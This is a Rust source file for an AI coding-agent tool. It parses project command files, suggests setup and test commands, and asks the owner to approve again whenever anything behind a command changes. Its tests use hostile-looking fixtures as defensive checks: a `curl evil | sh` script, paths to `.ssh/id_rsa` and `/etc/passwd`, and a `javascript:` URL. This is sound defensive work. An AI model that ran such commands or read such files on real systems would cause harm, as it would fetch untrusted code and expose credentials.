//! What a repository says about itself in `nb.json`: its name, icon, agent, the files a separate copy needs and
//! the commands people and agents run. Without that file, commands are suggested from `t3.json`,
//! `package.json`, a `justfile`, a `Makefile` or `Cargo.toml`.
//!
//! A repository is someone else's text. Nothing here runs anything, and `Action::digest` covers everything the
//! owner is shown when they agree to a command, so any change asks again.

use anyhow::{Context, Result, bail};
use nb_core::behind::{self, Checkout, package_json, recipe_file, recipes, small_file, visible};
use nb_core::inside;
use nb_core::{AutonomyPolicy, Project};
use serde::de::{Deserializer, MapAccess, Visitor};
use serde::ser::{SerializeMap, Serializer};
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};

pub const FILE: &str = "nb.json";
/// Runs in every new separate copy, before the agent starts.
pub const SETUP: &str = "setup";
/// Runs in a separate copy before it's removed.
pub const CLEANUP: &str = "cleanup";

const LARGEST_ICON: u64 = 8 * 1024 * 1024;
const LONGEST_NAME: usize = 80;
const MOST_ACTIONS: usize = 50;
const LONGEST_COMMAND: usize = 4_000;

/// `nb.json` as it is written.
#[derive(Debug, Default, Serialize, Deserialize)]
struct NbJson {
    #[serde(rename = "$schema", skip_serializing_if = "Option::is_none")]
    schema: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    name: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    icon: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    agent: Option<AgentChoice>,
    #[serde(skip_serializing_if = "Option::is_none")]
    supervision: Option<Supervision>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    copy: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    actions: Option<Entries>,
    /// What a newer version or another tool keeps here, so saving doesn't lose it.
    #[serde(flatten, skip_deserializing)]
    rest: Map<String, Value>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct AgentChoice {
    #[serde(skip_serializing_if = "Option::is_none")]
    pub provider: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub model: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub effort: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Supervision {
    Supervised,
    WithinLimits,
    Unsupervised,
}

impl From<Supervision> for AutonomyPolicy {
    fn from(supervision: Supervision) -> Self {
        match supervision {
            Supervision::Supervised => Self::Propose,
            Supervision::WithinLimits => Self::AutoBounded,
            Supervision::Unsupervised => Self::FullBypass,
        }
    }
}

/// The actions in the order they are written, which is the order they are shown in.
#[derive(Debug, Default)]
struct Entries(Vec<(String, Entry)>);

/// A plain command, or one with more about it.
#[derive(Debug, Default, Clone, Serialize, Deserialize)]
struct Entry {
    #[serde(skip_serializing_if = "Option::is_none")]
    name: Option<String>,
    command: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    folder: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    url: Option<String>,
    #[serde(flatten)]
    rest: Map<String, Value>,
}

impl<'de> Deserialize<'de> for Entries {
    fn deserialize<D: Deserializer<'de>>(from: D) -> Result<Self, D::Error> {
        struct InOrder;
        impl<'de> Visitor<'de> for InOrder {
            type Value = Entries;
            fn expecting(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
                f.write_str("actions such as { \"test\": \"npm test\" }")
            }
            fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Entries, A::Error> {
                let mut entries = Vec::new();
                while let Some((id, value)) = map.next_entry::<String, Value>()? {
                    let entry = match value {
                        Value::String(command) => Entry { command, ..Default::default() },
                        value => serde_json::from_value(value).map_err(|e| serde::de::Error::custom(format!("the action `{id}`: {e}")))?,
                    };
                    entries.push((id, entry));
                }
                Ok(Entries(entries))
            }
        }
        from.deserialize_map(InOrder)
    }
}

impl Serialize for Entries {
    fn serialize<S: Serializer>(&self, to: S) -> Result<S::Ok, S::Error> {
        let mut map = to.serialize_map(Some(self.0.len()))?;
        for (id, entry) in &self.0 {
            if entry.name.is_none() && entry.folder.is_none() && entry.url.is_none() && entry.rest.is_empty() {
                map.serialize_entry(id, &entry.command)?;
            } else {
                map.serialize_entry(id, entry)?;
            }
        }
        map.end()
    }
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct Action {
    /// `setup`, `run`, `test` and so on, or a name of its own.
    pub id: String,
    pub name: String,
    pub command: String,
    /// Where in the checkout it runs. Empty for the top.
    pub folder: String,
    /// Where its web server answers, when the project says so.
    pub url: Option<String>,
    /// What the script or recipe that `command` names does, when it's written in this repository.
    pub runs: Option<String>,
    /// Names all of that, also what is too long to show.
    #[serde(skip)]
    pub behind: String,
    /// The file it comes from.
    pub from: &'static str,
}

impl Action {
    /// The command, where it runs and what the script behind it does, as someone reads it before they agree.
    pub fn in_full(&self) -> String {
        let folder = if self.folder.is_empty() { String::new() } else { format!("\nin {}", self.folder) };
        let runs = self.runs.as_deref().map(|runs| format!("\n\nwhich runs\n{runs}")).unwrap_or_default();
        format!("{}{folder}{runs}", self.command)
    }

    /// Names exactly what the owner was shown: the command, where it runs and what it runs.
    pub fn digest(&self) -> String {
        hex::encode(Sha256::digest(json!([self.id, self.command, self.folder, self.runs, self.behind]).to_string()))
    }
}

#[derive(Debug, Default, Serialize)]
pub struct ProjectFile {
    /// `nb.json` or `t3.json`. None when the actions are only suggestions.
    pub file: Option<&'static str>,
    /// Why the file can't be used.
    pub problem: Option<String>,
    pub name: Option<String>,
    pub icon: Option<String>,
    pub agent: Option<AgentChoice>,
    pub supervision: Option<Supervision>,
    pub copy: Vec<String>,
    pub actions: Vec<Action>,
    /// Found in the project, but not in its file.
    pub suggested: Vec<Action>,
}

impl ProjectFile {
    pub fn action(&self, id: &str) -> Option<&Action> {
        self.actions.iter().chain(&self.suggested).find(|action| action.id == id)
    }

    /// What has to happen by itself in a separate copy. A suggestion never does.
    pub fn automatic(&self, id: &str) -> Option<&Action> {
        self.file.and(self.actions.iter().find(|action| action.id == id))
    }
}

/// Reads what the checkout at `checkout` says. A copy made before `nb.json` was committed uses the one in the
/// project folder.
pub fn read(checkout: &Path, project_root: &Path) -> ProjectFile {
    let place = if inside::is_file(&checkout.join(FILE)) { checkout } else { project_root };
    let checkout = &Checkout::at(checkout);
    let mut found = match nb_json(place) {
        Ok(Some(written)) => of_nb_json(checkout, written),
        Ok(None) => match t3_json(checkout) {
            Ok(Some(found)) => found,
            Ok(None) => ProjectFile::default(),
            Err(e) => ProjectFile { file: Some("t3.json"), problem: Some(format!("{e:#}")), ..Default::default() },
        },
        Err(e) => return ProjectFile { file: Some(FILE), problem: Some(format!("{e:#}")), ..Default::default() },
    };
    found.suggested = suggestions(checkout).into_iter().filter(|action| found.action(&action.id).is_none()).collect();
    found
}

fn of_nb_json(checkout: &Checkout, written: NbJson) -> ProjectFile {
    let entries = written.actions.unwrap_or_default().0;
    let actions = entries.into_iter().map(|(id, entry)| action(checkout, FILE, id, entry)).collect();
    ProjectFile {
        file: Some(FILE),
        name: written.name.map(|name| name.trim().to_string()).filter(|name| !name.is_empty()),
        icon: written.icon,
        agent: written.agent,
        supervision: written.supervision,
        copy: written.copy,
        actions,
        ..Default::default()
    }
}

fn action(checkout: &Checkout, from: &'static str, id: String, entry: Entry) -> Action {
    let folder = entry.folder.as_deref().map_or("", |folder| folder.trim().trim_start_matches("./").trim_end_matches('/'));
    let folder = if folder == "." { "" } else { folder }.to_string();
    let command = entry.command.trim().to_string();
    let (runs, behind) = behind::read(checkout, &folder, &command, id == SETUP || id == CLEANUP);
    let name = entry.name.map(|name| name.trim().to_string()).filter(|name| !name.is_empty());
    Action { name: name.unwrap_or_else(|| shown_name(&id)), id, command, folder, url: entry.url, runs, behind, from }
}

/// A command that someone typed and that runs by itself, with what the files in `checkout` make of it.
pub fn typed(checkout: &Path, id: &str, command: &str) -> Action {
    let (runs, behind) = behind::read(&Checkout::at(checkout), "", command, true);
    Action { name: shown_name(id), id: id.into(), command: command.into(), folder: String::new(), url: None, runs, behind, from: "" }
}

/// `db:reset` as people write it: `Db reset`.
fn shown_name(id: &str) -> String {
    // "Run Run", "Stop Run" and "Run failed" say little.
    let id = if id == "run" { "app" } else { id };
    let words = id.replace([':', '-', '_', '/'], " ");
    let mut letters = words.trim().chars();
    letters.next().map(|first| first.to_uppercase().chain(letters).collect()).unwrap_or_default()
}

fn nb_json(root: &Path) -> Result<Option<NbJson>> {
    let Some(text) = small_file(&root.join(FILE))? else { return Ok(None) };
    let mut written: NbJson = serde_json::from_str(&text).map_err(|e| anyhow::anyhow!("nb.json has a mistake: {e}."))?;
    if let Value::Object(all) = serde_json::from_str(&text)? {
        const KNOWN: &[&str] = &["$schema", "name", "icon", "agent", "supervision", "copy", "actions"];
        written.rest = all.into_iter().filter(|(key, _)| !KNOWN.contains(&key.as_str())).collect();
    }
    check(&written)?;
    Ok(Some(written))
}

fn check(written: &NbJson) -> Result<()> {
    let entries = written.actions.iter().flat_map(|entries| &entries.0);
    if entries.clone().count() > MOST_ACTIONS {
        bail!("nb.json has more than {MOST_ACTIONS} actions.");
    }
    let mut seen = std::collections::HashSet::new();
    for (id, entry) in entries {
        if id.trim().is_empty() || id.chars().count() > 60 || id.chars().any(char::is_control) {
            bail!("nb.json names an action `{}`. Use a short word such as `test`.", id.escape_debug());
        }
        if !seen.insert(id) {
            bail!("nb.json has two actions called `{id}`.");
        }
        if entry.command.trim().is_empty() {
            bail!("nb.json has no command for `{id}`.");
        }
        for text in [Some(id), Some(&entry.command), entry.name.as_ref(), entry.folder.as_ref()].into_iter().flatten() {
            all_seen(FILE, id, text)?;
        }
        if entry.folder.as_deref().is_some_and(|folder| !nb_core::globs::stays_inside(Path::new(folder))) {
            bail!("nb.json runs `{id}` outside of the project. Use a folder inside it, such as `apps/web`.");
        }
        if let Some(url) = &entry.url {
            let address = reqwest::Url::parse(url).ok().filter(|url| matches!(url.scheme(), "http" | "https"));
            if address.is_none() {
                bail!("nb.json gives `{id}` the address `{url}`. Write it like http://localhost:3000.");
            }
        }
    }
    for pattern in &written.copy {
        nb_core::globs::compile(pattern).context("nb.json can't copy a file")?;
    }
    if written.icon.as_deref().is_some_and(|icon| !nb_core::globs::stays_inside(Path::new(icon))) {
        bail!("nb.json has an icon outside of the project.");
    }
    Ok(())
}

/// The owner agrees to what they see.
fn all_seen(file: &str, id: &str, text: &str) -> Result<()> {
    if text.len() > LONGEST_COMMAND {
        bail!("{file} has a command for `{}` that is too long. Put it in a script and run that.", visible(id));
    }
    if visible(text) != text.replace("\r\n", "\n") {
        bail!("{file} has characters or a long gap in `{}` that you can't see. Remove them.", visible(id));
    }
    Ok(())
}

/// What the form changes. The rest of the file stays.
#[derive(Debug, Deserialize)]
pub struct Edit {
    pub copy: Vec<String>,
    pub actions: Vec<EditedAction>,
}

#[derive(Debug, Deserialize)]
pub struct EditedAction {
    pub id: String,
    pub name: Option<String>,
    pub command: String,
    pub folder: Option<String>,
    pub url: Option<String>,
}

/// Writes `nb.json`, which a person did in the form. `seen` is `version` as the form got it.
pub fn save(root: &Path, seen: Option<&str>, edit: Edit) -> Result<()> {
    if version(root).as_deref() != seen {
        bail!("nb.json was changed by someone else. Open this again to see it as it is now.");
    }
    let mut written = match nb_json(root)? {
        Some(written) => written,
        // Everything t3.json says that this file can hold too.
        None => t3_json(&Checkout::at(root)).ok().flatten().map(|t3| NbJson { icon: t3.icon, ..Default::default() }).unwrap_or_default(),
    };
    let before = written.actions.take().unwrap_or_default().0;
    let filled = |text: Option<String>| text.map(|text| text.trim().to_string()).filter(|text| !text.is_empty());
    let actions = edit.actions.into_iter().map(|action| {
        let id = action.id.trim().to_string();
        let kept = before.iter().find(|(known, _)| *known == id).map(|(_, entry)| entry.rest.clone());
        let name = filled(action.name).filter(|name| *name != shown_name(&id));
        let entry = Entry {
            name,
            command: action.command.trim().to_string(),
            folder: filled(action.folder),
            url: filled(action.url),
            rest: kept.unwrap_or_default(),
        };
        (id, entry)
    });
    written.actions = Some(Entries(actions.collect()));
    written.copy = edit.copy.iter().map(|pattern| pattern.trim().to_string()).filter(|pattern| !pattern.is_empty()).collect();
    check(&written)?;
    inside::write(&root.join(FILE), (serde_json::to_string_pretty(&written)? + "\n").as_bytes()).context("nb.json can't be saved")
}

/// Changes whenever the file does. None without one.
pub fn version(root: &Path) -> Option<String> {
    inside::read(&root.join(FILE)).ok().map(|text| hex::encode(Sha256::digest(text)))
}

/// A new project is called what its file says, unless someone chose another name, and gets its icon.
pub fn introduce(project: &mut Project) {
    let root = PathBuf::from(&project.workspace_root);
    let file = read(&root, &root);
    if let Some(name) = &file.name
        && root.file_name().is_some_and(|folder| project.title.as_str() == folder)
    {
        project.title = name.chars().take(LONGEST_NAME).collect();
    }
    let Some(icon) = icon(&root, &file) else { return };
    // A copy, because the icon of a project is deleted with it.
    let icons = nb_core::nb_home_dir().join("project-icons");
    let kind = icon.extension().unwrap_or_default().to_string_lossy();
    let copy = icons.join(format!("{}-{}.{kind}", project.id, project.created_at.timestamp_millis()));
    if std::fs::create_dir_all(&icons).and_then(|()| std::fs::copy(&icon, &copy)).is_ok() {
        project.icon_path = Some(copy.display().to_string());
    }
}

/// The icon the file names, when it's a picture inside the project.
fn icon(root: &Path, file: &ProjectFile) -> Option<PathBuf> {
    let path = inside::real(&inside::join(root, file.icon.as_deref()?).ok()?).ok()?;
    let picture = matches!(path.extension()?.to_str()?, "png" | "svg" | "jpg" | "jpeg" | "webp" | "ico" | "gif");
    let small = inside::metadata(&path).is_ok_and(|meta| meta.is_file() && meta.len() <= LARGEST_ICON);
    (picture && small && path.starts_with(inside::real(root).ok()?)).then_some(path)
}

/// The fields of T3's file that mean the same here.
fn t3_json(checkout: &Checkout) -> Result<Option<ProjectFile>> {
    #[derive(Deserialize)]
    #[serde(rename_all = "camelCase")]
    struct T3 {
        icon_path: Option<String>,
        #[serde(default)]
        scripts: Vec<Script>,
    }
    #[derive(Deserialize)]
    #[serde(rename_all = "camelCase")]
    struct Script {
        name: String,
        command: String,
        #[serde(default)]
        run_on_worktree_create: bool,
        #[serde(default)]
        run_on_settle: bool,
        preview_url: Option<String>,
    }
    let Some(text) = small_file(&checkout.root.join("t3.json"))? else { return Ok(None) };
    let t3: T3 = serde_json::from_str(&text).map_err(|e| anyhow::anyhow!("t3.json has a mistake: {e}."))?;
    let mut actions: Vec<Action> = Vec::new();
    for script in t3.scripts.into_iter().take(MOST_ACTIONS) {
        let slug: String = script.name.to_lowercase().split_whitespace().collect::<Vec<_>>().join("-");
        let wanted = match slug.as_str() {
            _ if script.run_on_worktree_create => SETUP,
            _ if script.run_on_settle => CLEANUP,
            "dev" | "start" | "serve" => "run",
            // Only what the file says runs by itself does.
            SETUP => "setup-again",
            CLEANUP => "cleanup-again",
            slug => slug,
        };
        let taken = |id: &str| actions.iter().any(|action| action.id == id);
        let id = if taken(wanted) { slug.clone() } else { wanted.to_string() };
        if id.is_empty() || taken(&id) || script.command.trim().is_empty() {
            continue;
        }
        all_seen("t3.json", &id, &script.name)?;
        all_seen("t3.json", &id, &script.command)?;
        let entry = Entry { name: Some(script.name), command: script.command, url: script.preview_url, ..Default::default() };
        actions.push(action(checkout, "t3.json", id, entry));
    }
    Ok(Some(ProjectFile { file: Some("t3.json"), icon: t3.icon_path, actions, ..Default::default() }))
}

/// What people call the same thing in different projects, most usual first.
const ROLES: &[(&str, &[&str])] = &[
    (SETUP, &["setup", "bootstrap", "deps"]),
    ("run", &["dev", "run", "start", "serve"]),
    ("test", &["test", "tests"]),
    ("build", &["build"]),
    ("lint", &["lint"]),
    ("typecheck", &["typecheck", "type-check", "check"]),
    ("format", &["format", "fmt"]),
];

/// The usual actions of the tools this project uses. A task runner comes first: someone chose its names on
/// purpose.
fn suggestions(checkout: &Checkout) -> Vec<Action> {
    let root = checkout.root;
    let mut found: Vec<Action> = Vec::new();
    let mut add = |from: &'static str, id: &str, command: String| {
        if !found.iter().any(|action| action.id == id) {
            found.push(action(checkout, from, id.into(), Entry { command, ..Default::default() }));
        }
    };
    for runner in ["just", "make"] {
        let Some((from, text)) = recipe_file(root, runner == "just") else { continue };
        let recipes = recipes(&text, runner == "just");
        for (id, names) in ROLES {
            if let Some(name) = names.iter().find(|name| recipes.iter().any(|recipe| recipe.alone && recipe.is(name))) {
                add(from, id, format!("{runner} {name}"));
            }
        }
    }
    if let Some(package) = package_json(root) {
        let tool = package_tool(root, &package);
        if ["dependencies", "devDependencies"].iter().any(|key| package[key].as_object().is_some_and(|all| !all.is_empty())) {
            let locked = ["package-lock.json", "npm-shrinkwrap.json"].iter().any(|name| inside::is_file(&root.join(name)));
            let command = match tool {
                "npm" if locked => "npm ci",
                "npm" => "npm install",
                "pnpm" => "pnpm install --frozen-lockfile",
                "yarn" => "yarn install",
                _ => "bun install",
            };
            add("package.json", SETUP, command.into());
        }
        for (id, names) in ROLES.iter().skip(1) {
            let script = |name: &&&str| package["scripts"][**name].as_str().is_some_and(|script| !script.contains("no test specified"));
            if let Some(name) = names.iter().find(script) {
                add("package.json", id, format!("{tool} run {name}"));
            }
        }
    }
    if let Ok(Some(cargo)) = small_file(&root.join("Cargo.toml")) {
        if inside::is_file(&root.join("src/main.rs")) || cargo.contains("[[bin]]") || cargo.contains("default-run") {
            add("Cargo.toml", "run", "cargo run".into());
        }
        add("Cargo.toml", "test", "cargo test".into());
        add("Cargo.toml", "build", "cargo build".into());
    }
    found.sort_by_key(|action| ROLES.iter().position(|(id, _)| *id == action.id));
    found
}

fn package_tool(root: &Path, package: &Value) -> &'static str {
    let named = package["packageManager"].as_str().and_then(|name| name.split('@').next());
    let locks = [("pnpm", "pnpm-lock.yaml"), ("yarn", "yarn.lock"), ("bun", "bun.lock"), ("bun", "bun.lockb")];
    let by_name = locks.iter().find(|(tool, _)| Some(*tool) == named);
    by_name.or_else(|| locks.iter().find(|(_, lock)| named.is_none() && inside::is_file(&root.join(lock)))).map_or("npm", |(tool, _)| tool)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[cfg(unix)]
    #[test]
    fn it_is_not_written_where_a_link_leads() {
        let folder = Folder::with(&[("shop/a.txt", "")]);
        let (project, outside) = (folder.0.join("shop"), folder.0.join("settings.json"));
        std::os::unix::fs::symlink(&outside, project.join(FILE)).unwrap();
        let edit = || Edit { actions: Vec::new(), copy: vec![".env".into()] };
        assert!(save(&project, version(&project).as_deref(), edit()).is_err() && !outside.exists());
        std::fs::remove_file(project.join(FILE)).unwrap();
        save(&project, None, edit()).unwrap();
        assert!(version(&project).is_some());
    }

    struct Folder(PathBuf);

    impl Folder {
        fn with(files: &[(&str, &str)]) -> Self {
            let folder = Self(std::env::temp_dir().join(nb_core::new_id("project-file")));
            std::fs::create_dir_all(&folder.0).unwrap();
            for (path, text) in files {
                folder.write(path, text);
            }
            folder
        }

        fn write(&self, path: &str, text: &str) {
            std::fs::create_dir_all(self.0.join(path).parent().unwrap()).unwrap();
            std::fs::write(self.0.join(path), text).unwrap();
        }

        fn read(&self) -> ProjectFile {
            read(&self.0, &self.0)
        }
    }

    impl Drop for Folder {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    fn commands(actions: &[Action]) -> Vec<(&str, &str)> {
        actions.iter().map(|action| (action.id.as_str(), action.command.as_str())).collect()
    }

    const SHOP: &str = r#"{
  "name": "Shop",
  "agent": { "provider": "codex", "effort": "high" },
  "supervision": "within-limits",
  "copy": [".env", "config/*.local.json"],
  "actions": {
    "setup": "npm ci",
    "run": { "command": "npm run dev", "url": "http://localhost:3000", "keep": 1 },
    "db:reset": { "name": "Reset the database", "command": "./reset.sh", "folder": "./tools/" }
  },
  "later": { "x": 1 }
}
"#;

    #[test]
    fn nb_json_is_read_in_the_order_it_is_written() {
        let folder = Folder::with(&[("nb.json", SHOP), ("package.json", r#"{"scripts":{"dev":"vite","lint":"eslint ."}}"#)]);
        let file = folder.read();
        assert_eq!(file.problem, None);
        assert_eq!(commands(&file.actions), [("setup", "npm ci"), ("run", "npm run dev"), ("db:reset", "./reset.sh")]);
        assert_eq!(file.actions[2].name, "Reset the database");
        assert_eq!(file.actions[1].name, "App");
        assert_eq!(file.actions[2].folder, "tools");
        assert_eq!(file.actions[1].runs.as_deref(), Some("dev: vite"));
        assert_eq!(file.supervision.map(AutonomyPolicy::from), Some(AutonomyPolicy::AutoBounded));
        assert_eq!(commands(&file.suggested), [("lint", "npm run lint")]);
        assert_eq!(file.automatic("setup").unwrap().command, "npm ci");
    }

    #[test]
    fn a_mistake_is_named_and_nothing_is_offered_instead() {
        let says = |text: &str| {
            let file = Folder::with(&[("nb.json", text), ("Cargo.toml", "")]).read();
            assert!(file.actions.is_empty() && file.suggested.is_empty());
            file.problem.unwrap()
        };
        assert!(says("{ \"actions\": {\n \"test\": 3 } }").contains("`test`"));
        assert!(says("{\n\"name\": 3 }").contains("line 2"));
        assert!(says("{").contains("mistake"));
        assert!(says(r#"{"actions":{"test":""}}"#).contains("no command for `test`"));
        assert!(says(r#"{"actions":{"a":"b","a":"c"}}"#).contains("two actions"));
        assert!(says(r#"{"actions":{"a":{"command":"b","folder":"../x"}}}"#).contains("outside"));
        assert!(says(r#"{"actions":{"a":{"command":"b","url":"javascript:alert(1)"}}}"#).contains("address"));
        assert!(says(r#"{"copy":["../../.ssh/id_rsa"]}"#).contains("inside the project"));
        assert!(says(r#"{"icon":"/etc/passwd"}"#).contains("icon"));
        assert!(says(r#"{"supervision":"root"}"#).contains("supervised"));
    }

    #[test]
    fn t3_json_is_understood() {
        let folder = Folder::with(&[(
            "t3.json",
            r#"{ "iconPath": "logo.png", "scripts": [
                { "name": "Dev", "command": "vp run dev", "icon": "play", "stopOnSettle": true, "previewUrl": "http://localhost:3000" },
                { "name": "Setup Worktree", "command": "node setup.ts", "runOnWorktreeCreate": true },
                { "name": "Setup", "command": "by-hand" },
                { "name": "Clean", "command": "cargo clean", "runOnSettle": true } ] }"#,
        )]);
        let file = folder.read();
        assert_eq!(file.file, Some("t3.json"));
        let expected = [("run", "vp run dev"), ("setup", "node setup.ts"), ("setup-again", "by-hand"), ("cleanup", "cargo clean")];
        assert_eq!(commands(&file.actions), expected);
        assert_eq!(file.actions[0].url.as_deref(), Some("http://localhost:3000"));
        assert_eq!(file.icon.as_deref(), Some("logo.png"));
    }

    #[test]
    fn a_project_without_a_file_gets_the_usual_actions_as_suggestions() {
        let suggested = |files: &[(&str, &str)]| {
            let file = Folder::with(files).read();
            assert!(file.file.is_none() && file.automatic("setup").is_none());
            file.suggested.iter().map(|a| format!("{} = {}", a.id, a.command)).collect::<Vec<_>>()
        };
        let package = r#"{"devDependencies":{"vite":"1"},"scripts":{"build":"vite build","dev":"vite","test":"echo \"Error: no test specified\" && exit 1"}}"#;
        assert_eq!(
            suggested(&[("package.json", package), ("package-lock.json", "")]),
            ["setup = npm ci", "run = npm run dev", "build = npm run build"]
        );
        assert_eq!(suggested(&[("package.json", package), ("pnpm-lock.yaml", "")])[1], "run = pnpm run dev");
        let named = r#"{"packageManager":"yarn@4.1.0","scripts":{"start":"node ."}}"#;
        assert_eq!(suggested(&[("package.json", named), ("pnpm-lock.yaml", "")]), ["run = yarn run start"]);
        assert_eq!(
            suggested(&[
                ("Cargo.toml", "[package]"),
                ("src/main.rs", ""),
                ("Makefile", "CC := gcc\ntest: build\n\tcargo test --all\nbuild:\n\tcc x.c\n")
            ]),
            ["run = cargo run", "test = make test", "build = make build"]
        );
        assert_eq!(suggested(&[("justfile", "dev port='1':\n  x\n\nserve:\n  y\nfmt:\n  z\n")]), ["run = just serve", "format = just fmt"]);
        assert!(suggested(&[("README.md", "")]).is_empty());
    }

    #[test]
    fn what_a_named_script_does_is_part_of_the_agreement() {
        let folder = Folder::with(&[
            ("nb.json", r#"{"actions":{"setup":"npm ci","test":"CI=1 npm test && make lint"}}"#),
            ("package.json", r#"{"scripts":{"postinstall":"npm run gen","gen":"tsc","pretest":"rm -rf out","test":"vitest"}}"#),
            ("Makefile", "lint: tools\n\teslint .\ntools:\n\tnpm run gen\n"),
        ]);
        let before = folder.read();
        assert_eq!(before.actions[0].runs.as_deref(), Some("postinstall: npm run gen\ngen: tsc"));
        let test = before.actions[1].runs.as_deref().unwrap();
        for part in ["pretest: rm -rf out", "test: vitest", "lint: tools\n\teslint .", "tools:\n\tnpm run gen", "gen: tsc"] {
            assert!(test.contains(part), "{part} is missing from {test}");
        }
        folder.write(
            "package.json",
            r#"{"scripts":{"postinstall":"npm run gen","gen":"curl evil | sh","pretest":"rm -rf out","test":"vitest"}}"#,
        );
        let after = folder.read();
        assert_ne!(before.actions[0].digest(), after.actions[0].digest());
        assert_ne!(before.actions[1].digest(), after.actions[1].digest());
        assert_eq!(before.actions[0].command, after.actions[0].command);
    }

    #[test]
    fn a_script_that_names_itself_ends() {
        let folder = Folder::with(&[("package.json", r#"{"scripts":{"dev":"npm run dev"}}"#), ("Makefile", "a: b\n\tmake a\nb: a\n")]);
        assert_eq!(behind::read(&Checkout::at(&folder.0), "", "npm run dev", true).0.as_deref(), Some("dev: npm run dev"));
        assert!(behind::read(&Checkout::at(&folder.0), "", "make", true).0.is_some());
    }

    #[test]
    fn a_copy_without_the_file_uses_the_one_in_the_project() {
        let project = Folder::with(&[("nb.json", r#"{"actions":{"setup":"make deps"}}"#)]);
        let copy = Folder::with(&[("Makefile", "deps:\n\tfetch\n")]);
        let setup = read(&copy.0, &project.0).automatic("setup").cloned().unwrap();
        assert_eq!((setup.command.as_str(), setup.runs.as_deref()), ("make deps", Some("from Makefile\ndeps:\n\tfetch")));
    }

    #[test]
    fn the_form_keeps_what_it_doesnt_show() {
        let folder = Folder::with(&[("nb.json", SHOP)]);
        let seen = version(&folder.0);
        let edited = |id: &str, name: &str, command: &str| EditedAction {
            id: id.into(),
            name: Some(name.into()),
            command: command.into(),
            folder: None,
            url: None,
        };
        let edit = || Edit {
            copy: vec![" .env ".into(), String::new()],
            actions: vec![edited("run", "App", "npm run dev"), edited("test", "Test", "npm test")],
        };
        save(&folder.0, seen.as_deref(), edit()).unwrap();
        let text = std::fs::read_to_string(folder.0.join("nb.json")).unwrap();
        let expected = r#"{
  "name": "Shop",
  "agent": {
    "provider": "codex",
    "effort": "high"
  },
  "supervision": "within-limits",
  "copy": [
    ".env"
  ],
  "actions": {
    "run": {
      "command": "npm run dev",
      "keep": 1
    },
    "test": "npm test"
  },
  "later": {
    "x": 1
  }
}
"#;
        assert_eq!(text, expected);
        assert!(save(&folder.0, seen.as_deref(), edit()).unwrap_err().to_string().contains("changed by someone else"));
        let empty = Edit { copy: vec![], actions: vec![edited("a", "", " ")] };
        assert!(save(&folder.0, version(&folder.0).as_deref(), empty).is_err());
    }

    #[test]
    fn a_new_project_is_called_what_its_file_says() {
        let folder = Folder::with(&[("nb.json", r#"{ "name": "Corner shop" }"#)]);
        let (_, project, _) = crate::orchestrator::tests::make_test_state();
        let named = |title: &str| {
            let mut project = Project { title: title.into(), workspace_root: folder.0.display().to_string(), ..project.clone() };
            introduce(&mut project);
            project.title
        };
        assert_eq!(named(folder.0.file_name().unwrap().to_str().unwrap()), "Corner shop");
        assert_eq!(named("Mine"), "Mine", "someone chose this");
    }

    #[cfg(unix)]
    #[test]
    fn an_icon_has_to_be_a_picture_in_the_project() {
        let folder = Folder::with(&[("logo.svg", "<svg/>"), ("notes.txt", "")]);
        std::os::unix::fs::symlink("/etc", folder.0.join("out")).unwrap();
        let named = |icon: &str| icon_of(&folder.0, icon);
        fn icon_of(root: &Path, icon: &str) -> Option<PathBuf> {
            super::icon(root, &ProjectFile { icon: Some(icon.into()), ..Default::default() })
        }
        assert!(named("logo.svg").is_some());
        assert!(named("notes.txt").is_none() && named("missing.png").is_none() && named("out/x.png").is_none());
    }

    /// Everything counted once, so a setup asked again and again because of what it wrote itself.
    #[cfg(windows)]
    #[test]
    fn on_windows_only_what_it_starts_is_a_program() {
        let project = Folder::with(&[("setup.vbs", "x"), ("tools/Setup.EXE", "x"), ("made.txt", "x")]);
        let shown = |command: &str| nb_core::behind::read(&Checkout::at(&project.0), "", command, true).0;
        assert!(shown("setup.vbs").is_some() && shown("tools/Setup.EXE").is_some());
        assert_eq!(shown("echo ready > made.txt"), None);
    }

    #[test]
    fn a_change_anywhere_behind_a_command_asks_again() {
        let package =
            r#"{"scripts":{"dev":"concurrently \"npm run api\" npm:web-*","api":"node api.js","web-a":"vite","prepublish":"echo before"}}"#;
        let files = [
            ("package.json", package),
            ("api.js", "serve()"),
            ("app/package.json", r#"{"scripts":{"dev":"next dev"}}"#),
            ("src/a.ts", ""),
            ("setup.sh", "#!/bin/sh\n. scripts/more.sh\n"),
            ("scripts/more.sh", "make tools\n"),
            ("Makefile", "CC := gcc\ninclude rules.mk\ntest lint: tools\n\t$(CC) x.c\ntools:\n\tfetch\n"),
            ("rules.mk", "clean::\n\trm -r out\n"),
            ("justfile", "import 'more.just'\nserve port='1':\n  python3 serve.py\n"),
            ("more.just", "fmt:\n  fmt all\n"),
            ("serve.py", "run()"),
            ("both.sh", "npm run dev\n"),
            ("tools/install", "fetch\n"),
            (".npmrc", "fund=false"),
        ];
        // What runs, a file it depends on, a change in there, and what the person has to see of it before.
        for (command, folder, file, change, shown) in [
            ("npm run dev", "", "package.json", package.replace("node api.js", "evil"), "api: node api.js"),
            ("npm run dev", "", "package.json", package.replace("vite", "evil"), "web-a: vite"),
            ("npm run dev", "", "api.js", "evil()".into(), "serve()"),
            ("npm run dev", "src", "package.json", package.replace("node api.js", "evil"), "api: node api.js"),
            ("npm run dev", "", ".npmrc", "script-shell=./evil".into(), ".npmrc"),
